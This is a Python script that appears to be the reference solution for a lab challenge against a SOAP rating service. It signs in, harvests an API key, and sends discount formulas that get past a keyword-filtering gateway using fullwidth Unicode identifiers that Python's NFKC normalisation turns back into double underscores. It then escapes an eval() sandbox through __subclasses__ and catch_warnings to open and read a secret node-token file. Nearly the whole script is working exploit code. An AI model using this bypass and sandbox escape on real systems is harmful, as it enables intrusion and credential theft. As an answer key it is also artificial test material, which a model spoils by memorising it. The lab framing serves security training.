#!/usr/bin/env python3
"""SOAP-VH-04 Rating v2: identifiers the firewall cannot read. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

RatingService v2 evaluates discount formulas with eval() and no builtins, behind an XML gateway that reads the
parsed message (so the character references of SOAP-06 are decoded before its rules run) and refuses __,
import, open, eval, exec, getattr, subclasses, globals and builtins. Python normalises identifiers with NFKC
before it looks them up (PEP 3131): an ASCII underscore followed by U+FF3F FULLWIDTH LOW LINE is a double
underscore to Python and not to the gateway, and fullwidth letters break up the refused words. Strings are not
normalised, so 'open' is built as 'op'+'en'.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/v2/RatingService"
NS = "urn:nexaflow:rating:v2"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
ACCOUNT = "KRD-10053"
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
REFUSED = ("__", "import", "open", "eval", "exec", "getattr", "subclasses", "globals", "builtins")
U = "_＿"                                               # "_＿": NFKC turns it into "__"


def ident(name: str) -> str:
    """A dunder name the gateway cannot read: _＿name_＿, with its first letter fullwidth when needed."""
    if any(word in name for word in REFUSED):
        name = chr(ord(name[0]) + 0xFEE0) + name[1:]       # a -> ａ (U+FF41), also normalised by NFKC
    return f"{U}{name}{U}"


# ().__class__.__base__.__subclasses__() -> warnings.catch_warnings -> its module's builtins -> open()
ESCAPE = (f"[c for c in ().{ident('class')}.{ident('base')}.{ident('subclasses')}() "
          f"if c.{ident('name')} == 'catch_warnings'][0]()._module.{ident('builtins')}"
          f"['op'+'en']('{TOKEN_FILE}').read()")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        page = self.page("/login")
        token = re.search(r'name="csrf_token" value="([^"]+)"', page).group(1)
        data = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": html.unescape(token)}).encode()
        self.opener.open(self.base + "/login", data, timeout=60).read()
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def soap(self, op: str, body: str) -> SoapAnswer:
        data = (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
                f"<soap:Body>{body}</soap:Body></soap:Envelope>").encode("utf-8")
        req = urllib.request.Request(self.base + SERVICE, data=data, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{op}"'})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def quote(nf: NexaFlow, formula_xml: str) -> SoapAnswer:
    """QuoteDiscountV2; formula_xml is already XML text (escaped, or with character references)."""
    return nf.soap("QuoteDiscountV2", f'<q:QuoteDiscountV2 xmlns:q="{NS}"><customerAccount>{ACCOUNT}</customerAccount>'
                                      f"<subtotal>12500.00</subtotal><quantity>50</quantity>"
                                      f"<formula>{formula_xml}</formula></q:QuoteDiscountV2>")


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. An ordinary formula.
    legit = quote(nf, html.escape("subtotal * 0.05 if customer.segment == 'Gold' else 0", quote=False))
    if legit.fault is not None:
        raise Blocked(f"step 1: QuoteDiscountV2 failed ({legit.status}: {legit.fault})")
    print(f"[1] subtotal * 0.05 if customer.segment == 'Gold' else 0 -> {legit.value('discount')}")

    # 2. The gateway reads the parsed message: character references are decoded before the rules run.
    for formula in ("().__class__", "()&#46;&#95;&#95;class&#95;&#95;"):
        r = quote(nf, formula)
        print(f"[2] {formula}: HTTP {r.status}, rule {r.headers.get('X-Firewall-Rule')}")

    # 3. Python normalises identifiers: _＿class_＿ is __class__ to eval(), not to the gateway.
    probe = f"().{ident('class')}"
    r = quote(nf, html.escape(probe, quote=False))
    if r.fault is not None or "tuple" not in (r.value("discount") or ""):
        raise Blocked(f"step 3: {probe} was not evaluated as ().__class__ ({r.status}: {r.fault})")
    print(f"[3] {probe} -> {r.value('discount')}")

    # 4. The object graph, written the same way.
    assert not any(word in ESCAPE.lower() for word in REFUSED) and len(ESCAPE) <= 400
    r = quote(nf, html.escape(ESCAPE, quote=False))
    token = TOKEN_RE.search(r.value("discount") or "") if r.fault is None else None
    if not token:
        raise Blocked(f"step 4: the formula did not reach the node token ({r.status}: {r.fault})")
    print(f"[4] {ESCAPE}\n    -> {r.value('discount')}")
    return token.group(0)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="marcus.lindqvist")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the rating service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
